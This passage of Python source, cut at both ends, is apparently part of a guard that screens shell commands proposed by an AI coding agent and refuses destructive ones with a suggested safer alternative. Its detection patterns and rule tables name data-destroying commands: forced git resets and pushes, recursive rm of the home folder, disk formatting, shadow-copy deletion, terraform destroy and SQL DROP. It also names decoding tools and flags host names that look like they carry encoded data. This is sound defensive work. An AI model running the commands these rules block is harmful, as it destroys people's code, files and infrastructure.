    if _PYTHONS.fullmatch(program):
        language = "python" if _python_source(words)[0] == "inline" else None
    elif program in _AWKS:
        language = "awk" if words else None
    elif program in ("deno", "bun"):
        language = "node" if words[:1] == ["eval"] or any(
            _INLINE_CODE_OPTIONS["node"].fullmatch(word) for word in words) else None
    else:
        inline = _INLINE_CODE_OPTIONS.get(program)
        language = None if inline is None or not any(inline.fullmatch(word) for word in words) else (
            {"nodejs": "node", "luajit": "lua"}.get(program, program))
    return None if language is None else (language, " ".join(words)[:MAX_INLINE_CODE])


# Recursive deletes in inline code (0.58), as cc-safety-net reads them: Python's shutil.rmtree, Node's rmSync
# and rm with recursive: true, Ruby's FileUtils.rm_rf and its kin, Perl's rmtree and remove_tree. The first
# argument is judged as a path: a text between quotes as it stands; the home folder's spellings
# (os.path.expanduser('~'), Path.home(), os.homedir()) as "~"; anything else as a path the line does not show.
_INLINE_TREE_DELETE = {
    "python": LazyPattern(r"\b(?:shutil\s*\.\s*)?rmtree\s*\(\s*([^,)]*)"),
    "node": LazyPattern(r"\b(?:rmSync|rm|rmdirSync|rmdir)\s*\(\s*([^,)]*),[^)]*recursive\s*:\s*true"),
    "ruby": LazyPattern(r"\bFileUtils\s*\.\s*(?:rm_rf|rm_r|remove_dir|remove_entry_secure|rmtree)\s*\(?\s*([^,)\s;]*)"),
    "perl": LazyPattern(r"\b(?:rmtree|remove_tree)\s*\(?\s*([^,)\s;]*)"),
}
_INLINE_LITERAL = LazyPattern(r"""r?(["'`])((?:(?!\1).)*)\1""")
_INLINE_HOME = LazyPattern(r"expanduser\s*\(\s*[\"']~[\"']|Path\s*\.\s*home\s*\(|homedir\s*\(|"
                           r"ENV\s*\[\s*[\"']HOME[\"']\s*\]|\$ENV\{\s*HOME\s*\}|Dir\s*\.\s*home|"
                           r"environ\s*\[\s*[\"']HOME[\"']\s*\]")


def _inline_tree_deletes(command: _Command) -> list[str] | None:
    """The paths inline code removes with everything below them (_INLINE_TREE_DELETE); None when it removes none."""
    code = _inline_code(command)
    pattern = _INLINE_TREE_DELETE.get(code[0]) if code else None
    if pattern is None:
        return None
    targets = []
    for found in pattern.finditer(code[1]):
        argument = found.group(1).strip()
        literal = _INLINE_LITERAL.fullmatch(argument)
        if literal is not None:
            targets.append(literal.group(2))
        elif _INLINE_HOME.search(argument):
            targets.append("~")
        else:
            targets.append(_SUBST)
    return targets or None


def _inline_network(command: _Command) -> str | None:
    """Why inline code is a network call: the name it reaches a network by."""
    code = _inline_code(command)
    found = _INLINE_NETWORK[code[0]].search(code[1]) if code else None
    if found is None:
        return None
    return f"code given to '{command.program}' that names '{_shortened(found.group(0).strip())}'"


def _inline_command_texts(command: _Command) -> list[str]:
    """The texts between quotes in inline code that starts a program, each to be read as a command line, and
    each list of such texts as one line (["curl", "-d", "x"])."""
    code = _inline_code(command)
    if code is None or not _INLINE_SPAWN.search(code[1]):
        return []

    def plain(text: str) -> str:
        return re.sub(r"\\(.)", r"\1", text)

    texts = []
    for found in _INLINE_LIST.finditer(code[1]):
        parts = [plain(next(group for group in part.groups() if group is not None))
                 for part in _INLINE_TEXT.finditer(found.group(1))]
        texts.append(" ".join(_quoted(part, "bash") for part in parts))
    for found in _INLINE_TEXT.finditer(code[1]):
        text = plain(next(group for group in found.groups() if group is not None))
        if text.strip():
            texts.append(text)
    return texts[:MAX_INLINE_TEXTS]


def _language_reads_input(command: _Command) -> bool:
    """True if a language interpreter takes the code it runs from its standard input (echo 'x' | python)."""
    program, words = command.program, list(command.words)
    if _PYTHONS.fullmatch(program):
        return _python_source(words)[0] == "stdin"
    inline = _INLINE_CODE_OPTIONS.get(program)
    if inline is None:
        return program in ("deno", "bun", "source", ".") and any(word in _STDIN_NAMES for word in words)
    for word in words:
        if word in _STDIN_NAMES:
            return True
        if not word.startswith("-") or inline.fullmatch(word):
            return False  # a script file, or code given inline
    return True


def _python_source(words: list[str]) -> tuple[str, str | None]:
    """Where python takes the code it runs: "inline" (-c), "module" (-m), "file" (with the file) or "stdin"."""
    i, n = 0, len(words)
    while i < n:
        word = words[i]
        if word in _STDIN_NAMES:
            return "stdin", None
        if word == "--":
            i += 1
            break
        if not word.startswith("-"):
            return "file", word
        i += 1
        if word.startswith("--"):
            i += 1 if word == "--check-hash-based-pycs" else 0
            continue
        letters = word[1:]
        for at, letter in enumerate(letters):
            if letter == "c":
                return "inline", None
            if letter == "m":
                return "module", None
            if letter in "WX":
                i += 1 if at + 1 == len(letters) else 0  # -W ignore, or -Wignore
                break
    if i < n and words[i] not in _STDIN_NAMES:
        return "file", words[i]
    return "stdin", None


def _script_of(command: _Command) -> str | None:
    """The script file a shell or an interpreter runs (bash -o pipefail x.sh, python -X dev x.py), if any."""
    call = _shell_call(command.program, list(command.words))
    if call is not None:
        return call.script
    if _PYTHONS.fullmatch(command.program):
        return _python_source(list(command.words))[1]
    if command.program in _INTERPRETERS:
        first = _positional(command.words)[:1]
        return first[0] if first else None
    return None


def _tar_extracts(words: Iterable[str]) -> bool:
    """tar -xf, tar xzf, tar --extract: tar writes the archive's files (into the folder after -C)."""
    words = list(words)
    if any(word in ("--extract", "--get") for word in words):
        return True
    return any(re.fullmatch(r"-[A-Za-z]*x[A-Za-z]*", word) for word in words) or bool(
        words and re.fullmatch(r"[A-Za-z]*x[A-Za-z]*", words[0]))


def _cpio_unpacks_or_copies(words: list[str]) -> bool:
    """cpio -p <folder> copies the files it is told of into the folder, and cpio -i unpacks an archive
    (into the folder after -D); with -t it only lists one, and -o writes an archive to its output."""
    letters = "".join(word[1:] for word in words if re.fullmatch(r"-[A-Za-z]+", word))
    if "--pass-through" in words or "p" in letters:
        return True
    return ("--extract" in words or "i" in letters) and "t" not in letters and "--list" not in words


def _awk_edits_in_place(words: list[str]) -> bool:
    """gawk's "-i inplace" (also -iinplace, --include inplace, --include=inplace): it writes each file it
    is given, where awk otherwise only reads them."""
    for index, word in enumerate(words):
        if word in ("-i", "--include") and words[index + 1:index + 2] == ["inplace"]:
            return True
        if word in ("-iinplace", "--include=inplace"):
            return True
    return False


def _python_unpacks(words: list[str]) -> bool:
    """python -m zipfile -e <archive> <folder> and python -m tarfile -e <archive> [<folder>]: the standard
    library's own unpackers. Listing an archive (-l) and making one (-c) write nothing a path here names."""
    module = _python_module(words)
    return module is not None and module[0] in ("zipfile", "tarfile") and any(
        word in ("-e", "--extract") for word in module[1])


def _words_begin(words: list[str], *first: str) -> bool:
    """Whether a program's words that are not options begin with these, in any case ("net use", "fsutil
    hardlink create"). Windows' own tools write an option with "/" as well as with "-"."""
    plain = [word.lower() for word in words if not word.startswith(("-", "/"))]
    return plain[:len(first)] == list(first)


def _certutil_writes(words: list[str]) -> bool:
    """certutil -decode <in> <out>, -decodehex, -encode and -encodehex write the file named last; its
    other verbs (-hashfile, -dump) only read what they are given."""
    return any(word.lstrip("-/").lower() in ("decode", "decodehex", "encode", "encodehex") for word in words)


def _fsutil_links(words: list[str]) -> bool:
    """fsutil hardlink create <new> <existing>: a second name for a file, made where the first path is."""
    return _words_begin(words, "hardlink", "create")


def _net_maps_a_drive(words: list[str]) -> bool:
    """net use X: <folder> gives the folder a drive letter, as subst does."""
    return _words_begin(words, "use")


# Programs that write only when they are run a certain way, each with the test for it. With the programs
# that always write (_PROGRAM_WRITERS) and the editors that write with -i (_IN_PLACE_EDITORS), this is
# the list of what counts as a writer: a word of such a command that names a protected file or folder
# is a write to it (_config_write), and so is a name xargs feeds it.
_WRITES_WHEN = {
    "tar": _tar_extracts, "bsdtar": _tar_extracts, "gtar": _tar_extracts,
    "cpio": _cpio_unpacks_or_copies,
    "awk": _awk_edits_in_place, "gawk": _awk_edits_in_place,
    "certutil": _certutil_writes,
    "fsutil": _fsutil_links,
    "net": _net_maps_a_drive,
}


def _gives_a_second_name(program: str, words: list[str]) -> bool:
    """Whether a command makes a link to, or puts a drive letter or a folder onto, what it is given."""
    return program in _SECOND_NAMERS or program == "net" and _net_maps_a_drive(words)


def _writes_as_it_is_run(program: str, words: list[str]) -> bool:
    """Whether a program that writes only when run a certain way is run that way here (_WRITES_WHEN); the
    same for a Python that runs one of the standard library's unpackers, whatever that Python is called."""
    test = _WRITES_WHEN.get(program)
    if test is not None:
        return test(words)
    return bool(_PYTHONS.fullmatch(program)) and _python_unpacks(words)


def _decodes(command: _Command) -> bool:
    """base64 -d, openssl base64 -d, xxd -r, certutil -decode: text turned back into what it hid."""
    words = [word.lower() for word in command.words]
    if command.program == "base64":
        return any(word in ("-d", "--decode", "-D") or re.fullmatch(r"-[a-z]*d[a-z]*", word) for word in words)
    if command.program == "openssl":
        return "-d" in words
    if command.program == "xxd":
        return any(word.startswith("-r") for word in words)
    if command.program == "certutil":
        return any(word.lstrip("-/") in ("decode", "decodehex") for word in words)
    return False


def _encoded_host(command: _Command) -> str | None:
    """A host name in a network command's words that looks like it carries data."""
    for word in (*command.words, *command.targets):
        if word.startswith("-"):
            word = word.partition("=")[2]
            if not word:
                continue
        socket = _DEV_SOCKET.search(word)
        found = _URL_HOST.match(word)
        host = socket.group(1) if socket else found.group(1) if found else None
        if host is None:
            bare = _BARE_HOST.fullmatch(word)
            host = bare.group(1) if bare else None
        if not host:
            continue
        for label in host.lower().split("."):
            why = _encoded_label(label)
            if why:
                return f"host '{host}': {why}"
    return None


def _encoded_label(label: str) -> str | None:
    if _SUBST in label:
        return "a label built from a command's output"
    if len(label) >= _LONG_LABEL:
        return f"a label of {len(label)} characters"
    has_digit = any(ch.isdigit() for ch in label)
    has_letter = any(ch.isalpha() for ch in label)
    if has_digit and has_letter and (_HEX_LABEL.fullmatch(label) or _BASE32_LABEL.fullmatch(label)):
        return "a label that looks like hex or base32"
    return None


# ---- destructive commands (see "Destructive commands" in the module docstring) -------------------------

# Every rule a destructive finding names, with the safer way the agent is told about instead: policy.py puts it
# after the neutral refusal and before the ref. The rule's name reaches the operator only, as a rule id does.
DESTRUCTIVE_RULES: dict[str, str] = {
    "destructive.git.reset-hard": "commit or stash the changes first, or use git reset --soft or --keep",
    "destructive.git.reset-merge": "commit or stash the changes first, or use git reset --keep",
    "destructive.git.checkout-paths": "commit or stash the changes first (git stash keeps them)",
    "destructive.git.checkout-force": "commit or stash the changes first, then check out without --force",
    "destructive.git.restore-worktree": "use git restore --staged to unstage, or git stash to keep the changes",
    "destructive.git.switch-discard": "commit or stash the changes first, then switch without discarding them",
    "destructive.git.clean-force": "run git clean -n first to see what it would remove",
    "destructive.git.rm-force": "use git rm --cached, or git rm -n to see what it would remove",
    "destructive.git.push-force": "use git push --force-with-lease",
    "destructive.git.push-delete": "check that the branch or tag is merged and unused, and ask the person to delete it",
    "destructive.git.push-mirror": "push the branches you mean by name",
    "destructive.git.branch-force-delete": "use git branch -d, which keeps a branch that is not merged",
    "destructive.git.abort": "keep the resolved files first (git stash or a copy), then abort",
    "destructive.git.tag-delete": "keep the tag, or ask the person to delete it",
    "destructive.git.reflog-delete": "leave the reflog alone: it is how lost commits are found again",
    "destructive.git.stash-drop": "use git stash pop or git stash apply, which keep the changes",
    "destructive.git.stash-clear": "use git stash list, and pop or apply the entries you need",
    "destructive.git.worktree-remove-force": "use git worktree remove without --force, which keeps a worktree with "
                                             "changes",
    "destructive.git.rewrite-history": "rewrite history in a fresh clone, with a backup of the repository",
    "destructive.git.update-ref-delete": "use git branch -d, which keeps a branch that is not merged",
    "destructive.gh.repo-delete": "ask the person to delete the repository",
    "destructive.gh.api-delete": "ask the person to make the deletion",
    "destructive.fs.rm-root-or-home": "delete only what the task needs, by its path inside the working folder",
    "destructive.fs.rm-git": "leave the .git folder alone: git's own commands change it safely",
    "destructive.fs.rm-workdir": "delete only the files or folders the task needs, by name",
    "destructive.fs.rm-outside-workdir": "delete inside the working folder or a temporary folder, or ask the person",
    "destructive.fs.rm-no-workdir": "delete by a path inside the working folder or a temporary folder",
    "destructive.fs.device-write": "do not write to a disk device or make a file system from here",
    "destructive.fs.shred": "delete with rm, or move the file to a temporary folder",
    "destructive.proc.kill-all": "stop only the processes the task started, by their id or their name",
    "destructive.infra.delete": "show what would be removed first (terraform plan -destroy, kubectl delete "
                                "--dry-run=client) and ask the person to run the deletion",
    "destructive.db.drop": "ask the person to drop it, after a backup",
}
# The rules that turn on the folder a line runs in, which a command written in a file (scan-repo, doctor) has
# not: there a delete by a relative path or a variable says nothing (stands_in_any_folder).
_RULES_OF_THE_FOLDER = frozenset({"destructive.fs.rm-workdir", "destructive.fs.rm-outside-workdir",
                                  "destructive.fs.rm-no-workdir"})
# From the most to the least harmful: of a command's targets, the one first in this order is named.
_DELETE_RULES = ("destructive.fs.rm-root-or-home", "destructive.fs.rm-git", "destructive.fs.rm-workdir",
                 "destructive.fs.rm-outside-workdir", "destructive.fs.rm-no-workdir")
_ROOT_OR_HOME, _GIT_FOLDER, _WORKDIR, _OUTSIDE, _NO_WORKDIR = _DELETE_RULES


def stands_in_any_folder(finding: Finding) -> bool:
    """Whether a finding holds wherever the command runs: every one but a destructive finding of a delete
    whose target is judged against the working folder (_RULES_OF_THE_FOLDER)."""
    return finding.rule not in _RULES_OF_THE_FOLDER


# ---- git and gh ----

class _GitWords(NamedTuple):
    """A git subcommand's words as its option reader sees them (_git_words)."""

    letters: str  # every short option letter given
    names: tuple[tuple[str, str], ...]  # long options given, lowercased without "--", with their values
    plain: tuple[str, ...]  # the words that are no option, those after "--" too
    paths: tuple[str, ...]  # the words after "--"


def _git_words(words: Iterable[str], letters_with_value: str = "", names_with_value: tuple[str, ...] = ()
               ) -> _GitWords:
    """Read a git subcommand's words: groups of letters (-fdx), a letter whose value is the rest of its word or
    the next word (letters_with_value), --name and --name=value (names_with_value take the next word when
    they have no "="), and "--", after which every word is a path."""
    words = list(words)
    letters: list[str] = []
    names: list[tuple[str, str]] = []
    plain: list[str] = []
    i = 0
    while i < len(words):
        word = words[i]
        i += 1
        if word == "--":
            plain.extend(words[i:])
            return _GitWords("".join(letters), tuple(names), tuple(plain), tuple(words[i:]))
        if word.startswith("--"):
            name, equals, value = word[2:].partition("=")
            if not equals and name.lower() in names_with_value and i < len(words):
                value, i = words[i], i + 1
            names.append((name.lower(), value))
        elif word.startswith("-") and len(word) > 1:
            for at, letter in enumerate(word[1:], start=2):
                letters.append(letter)
                if letter in letters_with_value:
                    i += 1 if at == len(word) else 0  # the value is the next word, or the rest of this one
                    break
        else:
            plain.append(word)
    return _GitWords("".join(letters), tuple(names), tuple(plain), ())


def _given(read: _GitWords, letter: str, *names: str) -> bool:
    """Whether the letter or one of the long names is given. git takes a long option by any start of its name
    (a start that two options share it refuses), so a start counts as the name."""
    return bool(letter) and letter in read.letters or any(
        given and name.startswith(given) for given, _ in read.names for name in names)


def _git_rule(subcommand: str, words: list[str]) -> str | None:
    """The rule a git subcommand and its words fall under (from git-scm.com's page of each, and cc-safety-net's
    list, read 2026-12-10), or None."""
    if subcommand in ("filter-branch", "filter-repo"):
        return "destructive.git.rewrite-history"
    if subcommand == "reset":
        read = _git_words(words)
        return ("destructive.git.reset-hard" if _given(read, "", "hard") else
                "destructive.git.reset-merge" if _given(read, "", "merge") else None)
    if subcommand == "checkout":
        read = _git_words(words, "bB", ("orphan", "pathspec-from-file"))
        if _given(read, "f", "force"):
            return "destructive.git.checkout-force"
        # A branch is one word; files are given after "--", as ".", or after the commit they come from.
        if read.paths or _given(read, "", "pathspec-from-file") or "." in read.plain or len(read.plain) > 1:
            return "destructive.git.checkout-paths"
        return None
    if subcommand == "restore":
        read = _git_words(words, "s", ("source", "pathspec-from-file"))
        to_the_files = _given(read, "W", "worktree") or not _given(read, "S", "staged")
        if to_the_files and (read.plain or _given(read, "", "pathspec-from-file")):
            return "destructive.git.restore-worktree"
        return None
    if subcommand == "switch":
        read = _git_words(words, "cC", ("orphan",))
        return "destructive.git.switch-discard" if _given(read, "f", "force", "discard-changes") else None
    if subcommand == "clean":
        read = _git_words(words, "e", ("exclude",))
        forced = _given(read, "f", "force") and not _given(read, "n", "dry-run")
        return "destructive.git.clean-force" if forced else None
    if subcommand == "rm":
        read = _git_words(words, "", ("pathspec-from-file",))
        forced = _given(read, "f", "force") and not _given(read, "n", "dry-run") and not _given(read, "", "cached")
        return "destructive.git.rm-force" if forced else None
    if subcommand == "push":
        read = _git_words(words, "o", ("repo", "receive-pack", "exec", "push-option"))
        if _given(read, "", "mirror"):
            return "destructive.git.push-mirror"
        # "+main" pushes main whatever the remote holds; ":old" pushes nothing over old, which deletes it.
        if _given(read, "f", "force") or any(word.startswith("+") for word in read.plain):
            return "destructive.git.push-force"
        if _given(read, "d", "delete", "prune") or any(word.startswith(":") and word != ":" for word in read.plain):
            return "destructive.git.push-delete"
        return None
    if subcommand == "branch":
        read = _git_words(words, "u", ("set-upstream-to", "format", "sort", "points-at", "contains", "no-contains",
                                       "merged", "no-merged"))
        if "D" in read.letters or _given(read, "d", "delete") and _given(read, "f", "force"):
            return "destructive.git.branch-force-delete"
        return None
    if subcommand in ("rebase", "merge"):
        return "destructive.git.abort" if _given(_git_words(words, "sXCm"), "", "abort") else None
    if subcommand == "tag":
        return "destructive.git.tag-delete" if _given(_git_words(words, "mFu"), "d", "delete") else None
    if subcommand == "update-ref":
        return "destructive.git.update-ref-delete" if _given(_git_words(words, "m"), "d", "stdin") else None
    read = _git_words(words, "m")
    action = read.plain[0].lower() if read.plain else ""
    if subcommand == "stash" and action in ("drop", "clear"):
        return f"destructive.git.stash-{action}"
    if subcommand == "worktree" and action == "remove" and _given(read, "f", "force"):
        return "destructive.git.worktree-remove-force"
    if subcommand == "reflog" and (action == "delete" or action == "expire" and any(
            name.startswith("expire") and value.lower() in ("now", "all") for name, value in read.names)):
        return "destructive.git.reflog-delete"
    return None


def _gh_rule(words: list[str]) -> str | None:
    """gh repo delete, and gh api with the method DELETE (-X DELETE, -XDELETE, --method=DELETE)."""
    lowered = [word.lower() for word in words]
    if lowered[:2] == ["repo", "delete"]:
        return "destructive.gh.repo-delete"
    if lowered[:1] != ["api"]:
        return None
    for at, word in enumerate(lowered):
        following = lowered[at + 1] if at + 1 < len(lowered) else ""
        method = (word[2:] if word.startswith("-x") and len(word) > 2 else following if word in ("-x", "--method")
                  else word.partition("=")[2] if word.startswith("--method=") else "")
        if method == "delete":
            return "destructive.gh.api-delete"
    return None


# ---- what a delete removes ----

# rm's recursive option, and PowerShell's Remove-Item (and its aliases): its parameters that take a value, the
# paths among them, and those that are switches. A start of a name counts as the name, as PowerShell takes it.
_REMOVE_ITEM = frozenset({"remove-item", "ri"})
_REMOVE_ITEM_ALIASES = frozenset({"rm", "del", "erase", "rd", "rmdir"})  # in PowerShell; cmd's own with /s
_REMOVE_ITEM_SWITCHES = ("force", "confirm", "verbose", "debug")
_REMOVE_ITEM_VALUES = ("path", "literalpath", "lp", "pspath", "filter", "include", "exclude", "credential",
                       "stream")
_REMOVE_ITEM_PATHS = ("path", "literalpath", "lp", "pspath")
_CMD_SWITCH = LazyPattern(r"/[A-Za-z?](:\S*)?")
# What find runs on each file it finds that deletes it.
_FIND_DELETERS = frozenset({"rm", "rmdir", "unlink", "shred", "rimraf"})
_FIND_LEADING = frozenset({"-H", "-L", "-P"})
# The tests of find that choose some of what it finds (GNU find's manual).
_FIND_TESTS = frozenset({"-name", "-iname", "-path", "-ipath", "-wholename", "-iwholename", "-regex", "-iregex",
                         "-type", "-xtype", "-mtime", "-mmin", "-atime", "-amin", "-ctime", "-cmin", "-size", "-empty",
                         "-user", "-group", "-uid", "-gid", "-nouser", "-nogroup", "-perm", "-lname", "-ilname",
                         "-links", "-inum", "-samefile", "-used", "-executable", "-readable", "-writable"})
# rsync's options that delete on the destination, and its options that take the next word as their value.
_RSYNC_VALUES = frozenset({"-e", "--rsh", "-f", "--filter", "-T", "--temp-dir", "-M", "--remote-option",
                           "--exclude", "--include", "--exclude-from", "--include-from", "--files-from",
                           "--password-file", "--port", "--backup-dir", "--suffix", "--chmod", "--log-file",
                           "--partial-dir", "--compare-dest", "--copy-dest", "--link-dest", "--timeout",
                           "--bwlimit", "--max-size", "--min-size", "--rsync-path", "--out-format", "--chown"})
# The package runners that may run rimraf (dcg's v0.18.0 notes: "including through npx, bunx"), and the
# package managers whose subcommand runs a package (npm exec / npm x, pnpm dlx, yarn dlx, bun x).
_PACKAGE_RUNNERS = frozenset({"npx", "bunx", "pnpx"})
_RUNNER_SUBCOMMANDS = {"npm": ("exec", "x"), "pnpm": ("dlx",), "yarn": ("dlx",), "bun": ("x",)}
_RUNNER_VALUES = frozenset({"-p", "--package", "-c", "--call"})
# Writes to a disk itself, and making a file system on one (dd of=/dev/sda, mkfs.ext4, PowerShell's
# Format-Volume and Clear-Disk).
_DEVICE_WRITERS = frozenset({"mkfs", "mke2fs", "mkswap", "wipefs", "format-volume", "clear-disk", "diskpart",
                             "sgdisk"})
# Windows tools that wipe a disk or what keeps it recoverable (0.58): format of a drive letter, the shadow copies
# that System Restore and backups keep (vssadmin delete shadows, wmic shadowcopy delete), cipher /w, which
# writes over free space, and bcdedit /deletevalue's cousin "/delete". dcg's windows packs list them.
_DRIVE_LETTER = LazyPattern(r"[A-Za-z]:\\?")
# Deletes of infrastructure (0.58), as dcg's packs list them: (program, words that must come first, in order,
# any of their spellings). A subcommand the table does not name is ordinary.
_INFRA_DELETES: dict[str, tuple[tuple[str, ...], ...]] = {
    "terraform": (("destroy",), ("apply", "-destroy"), ("apply", "--destroy")),
    "tofu": (("destroy",), ("apply", "-destroy")),
    "kubectl": (("delete",),),
    "helm": (("uninstall",), ("delete",)),
    "docker": (("system", "prune"), ("volume", "prune"), ("volume", "rm"), ("image", "prune")),
    "podman": (("system", "prune"), ("volume", "prune"), ("volume", "rm")),
    "pulumi": (("destroy",),),
    "aws": (("s3", "rb"), ("cloudformation", "delete-stack"), ("rds", "delete-db-instance"),
            ("dynamodb", "delete-table"), ("ec2", "terminate-instances")),
    "gcloud": (("projects", "delete"), ("sql", "instances", "delete"), ("compute", "instances", "delete"),
               ("container", "clusters", "delete")),
    "az": (("group", "delete"),),
}
# A statement that removes a database's data, given to a client on its line (psql -c, mysql -e, sqlite3 db "...").
_SQL_DROP = LazyPattern(r"\b(?:drop\s+(?:database|schema|table)|truncate\s+(?:table\s+)?\w)", re.IGNORECASE)
_SQL_CLIENTS = frozenset({"psql", "mysql", "mariadb", "sqlite3", "sqlcmd", "cockroach", "clickhouse-client"})
_HARMLESS_DEVICES = ("/dev/null", "/dev/zero", "/dev/stdout", "/dev/stderr", "/dev/tty", "/dev/fd/")
_MAX_DELETE_READINGS = 256  # paths of one command judged; a command with more counts as reaching outside


def _rm_targets(words: Iterable[str]) -> list[str] | None:
    """The paths a Bash rm removes recursively (-r, -R, --recursive or a start of it, anywhere among its words, as
    GNU getopt reads them). Without -r, only the paths whose last part has a wildcard ("rm -f ~/*" removes every
    file of the home folder); None when there is none."""
    recursive, targets, options = False, [], True
    for word in words:
        if options and word == "--":
            options = False
        elif options and word.startswith("--"):
            name = word[2:].partition("=")[0].lower()
            recursive = recursive or bool(name) and "recursive".startswith(name)
        elif options and word.startswith("-") and len(word) > 1:
            recursive = recursive or "r" in word[1:] or "R" in word[1:]
        else:
            targets.append(word)
    if recursive:
        return targets
    # A wildcard after a variable the reader cannot place ("rm $build*", "rm $*") is an everyday cleanup: only a
    # path that lands somewhere known counts.
    matched = [target for target in targets if any(mark in re.split(r"[\\/]", target)[-1] for mark in _WILDCARDS)
               and _place(target).anchor != "?"]
    return matched or None


# What lists the items a Remove-Item in the same pipeline is handed (0.58): their path words, and the options
# that take a value or select some items only.
_ITEM_LISTERS = frozenset({"get-childitem", "gci", "ls", "dir", "get-item", "gi"})
_LISTER_VALUES = ("path", "literalpath", "lp", "pspath", "filter", "include", "exclude", "depth", "attributes",
                  "credential")
_LISTER_SELECTS = ("filter", "include", "exclude", "depth", "attributes", "file", "directory", "hidden",
                   "readonly", "system")
_DOTNET_DIRECTORY_DELETE = LazyPattern(r"\[(?:system\.)?io\.directory\]::delete", re.IGNORECASE)
_DOTNET_PROCESS_START = LazyPattern(r"\[(?:system\.)?diagnostics\.process\]::start", re.IGNORECASE)


def _dotnet_started_texts(command: _Command) -> list[str]:
    """The command line [Diagnostics.Process]::Start('program', 'arguments') runs, as PowerShell's call operator
    would run it (0.58), as Start-Process is read; Unreadable when the program is chosen when the line runs (a
    variable, a ProcessStartInfo built elsewhere)."""
    if command.shell != "powershell" or not any(_DOTNET_PROCESS_START.fullmatch(word) for word in command.words[:1]):
        return []
    groups = list(command.groups)
    if not groups or "$" in groups[0] or _SUBST in groups[0]:
        raise Unreadable("the program is chosen when the command runs (a variable or a command's output)")
    arguments = " ".join(groups[1:2])
    if _SUBST in arguments:
        raise Unreadable("the program's words are a command's output")
    return [f"& {_quoted(groups[0], 'powershell')} {arguments}".rstrip()]


def _piped_remove_item(command: _Command, earlier: list[_Command]) -> list[str] | None:
    """The places a PowerShell Remove-Item removes when the pipeline hands it the items (0.58); None when it
    names its own paths, is not handed anything, or removes nothing (-WhatIf).

    "Get-ChildItem ~ | Remove-Item -Recurse" removes every entry of the home folder, as "rm -rf ~/*" does: the
    folder a Get-ChildItem at the pipeline's start lists is judged, with "/*" after it when neither command
    recurses (files only go) and "/_" when the listing selects some items (-Filter, -Include, -File ...). A
    Get-Item hands on the item itself. Anything else hands on what the reader cannot see.
    """
    program = command.program
    if command.shell != "powershell" or command.position == 0 or not (
            program in _REMOVE_ITEM or program in _REMOVE_ITEM_ALIASES):
        return None
    recursive, whatif, paths = _remove_item_words(list(command.words))
    if whatif or paths:
        return None
    feeder = earlier[0] if earlier else None
    if feeder is None or feeder.position != 0 or feeder.program not in _ITEM_LISTERS:
        return [_SUBST] if recursive else None
    listed, listing_recurses, selects = _lister_words(list(feeder.words))
    listed = listed or ["."]
    if feeder.program in ("get-item", "gi"):
        return listed if recursive else None
    if selects or len(earlier) > 1:  # a filter, or a command between them (Where-Object) that picks some
        return [path.rstrip("/\\") + "/_" for path in listed]
    if recursive or listing_recurses:
        return listed
    return [path.rstrip("/\\") + "/*" for path in listed]


def _lister_words(words: list[str]) -> tuple[list[str], bool, bool]:
    """A Get-ChildItem's (or Get-Item's) paths, whether it recurses, and whether it lists some items only."""
    paths, recurses, selects = [], False, False
    i = 0
    while i < len(words):
        word = words[i]
        i += 1
        if not (word.startswith("-") and len(word) > 1):
            paths.extend(part for part in word.split(",") if part)
            continue
        name, colon, value = word[1:].partition(":")
        name = name.lower()
        if name and "recurse".startswith(name) and len(name) > 1:
            recurses = value.lower() not in ("$false", "0") if colon else True
            continue
        if any(full.startswith(name) for full in _LISTER_SELECTS) and len(name) > 1:
            selects = True
        if any(full.startswith(name) for full in _LISTER_VALUES) and len(name) > 1:
            if not colon and i < len(words):
                value, i = words[i], i + 1
            if any(full.startswith(name) for full in ("path", "literalpath", "lp", "pspath")):
                paths.extend(part for part in value.split(",") if part)
    return paths, recurses, selects


def _remove_item_words(words: list[str]) -> tuple[bool, bool, list[str]]:
    """A Remove-Item's (recursive, -WhatIf given, the paths it names)."""
    recursive, whatif, targets = False, False, []
    i = 0
    while i < len(words):
        word = words[i]
        i += 1
        if not (word.startswith("-") and len(word) > 1):
            targets.extend(part for part in word.split(",") if part)
            continue
        name, colon, value = word[1:].partition(":")
        name = name.lower()
        if "recurse".startswith(name):
            recursive = value.lower() not in ("$false", "0") if colon else True
        elif len(name) > 1 and "whatif".startswith(name):
            whatif = True
        elif any(full.startswith(name) for full in _REMOVE_ITEM_SWITCHES):
            continue
        elif any(full.startswith(name) for full in _REMOVE_ITEM_VALUES):
            if not colon and i < len(words):
                value, i = words[i], i + 1
            if any(full.startswith(name) for full in _REMOVE_ITEM_PATHS):
                targets.extend(part for part in value.split(",") if part)
    return recursive, whatif, targets


def _infra_delete(program: str, lowered: list[str]) -> str | None:
    """The evidence of a delete of infrastructure (_INFRA_DELETES), or None."""
    positional = _positional(lowered, _SENDING_OPTIONS_WITH_VALUE)  # "kubectl -n prod delete": past -n's value
    for start in _INFRA_DELETES.get(program, ()):
        words = [word for word in start if not word.startswith("-")]
        flags = [word for word in start if word.startswith("-")]
        if positional[:len(words)] == words and all(flag in lowered for flag in flags):
            if program == "aws" and start == ("s3", "rb") and "--force" not in lowered:
                continue
            return f"program '{program}' with '{' '.join(start)}'"
    if program == "aws" and lowered[:2] == ["s3", "rm"] and "--recursive" in lowered:
        return "program 'aws' with 's3 rm --recursive'"
    return None


def _remove_item_targets(words: list[str]) -> list[str] | None:
    """The paths PowerShell's Remove-Item removes with -Recurse; None without it, or with -WhatIf."""
    recursive, targets = False, []
    i = 0
    while i < len(words):
        word = words[i]
        i += 1
        if not (word.startswith("-") and len(word) > 1):
            targets.extend(part for part in word.split(",") if part)
            continue
        name, colon, value = word[1:].partition(":")
        name = name.lower()
        if "recurse".startswith(name):
            recursive = value.lower() not in ("$false", "0") if colon else True
        elif len(name) > 1 and "whatif".startswith(name):
            return None  # nothing is removed
        elif any(full.startswith(name) for full in _REMOVE_ITEM_SWITCHES):
            continue
        elif any(full.startswith(name) for full in _REMOVE_ITEM_VALUES):
            if not colon and i < len(words):
                value, i = words[i], i + 1
            if any(full.startswith(name) for full in _REMOVE_ITEM_PATHS):
                targets.extend(part for part in value.split(",") if part)
    return targets if recursive else None


def _find_starts(words: list[str]) -> list[str]:
    """What find reaches: the folders it searches (the words before its first test, past -H, -L, -P, -O<n> and
    -D <x>; "." for none, as GNU find takes it), or, when it tests what it finds (-name, -type ...), a
    child of each ("./_"): it then removes some of the folder's entries, not the folder."""
    i = 0
    while i < len(words) and (words[i] in _FIND_LEADING or words[i].startswith("-O") or words[i] == "-D"):
        i += 2 if words[i] == "-D" else 1
    starts = []
    for word in words[i:]:
        if word.startswith("-") or word in ("(", "!", ","):
            break
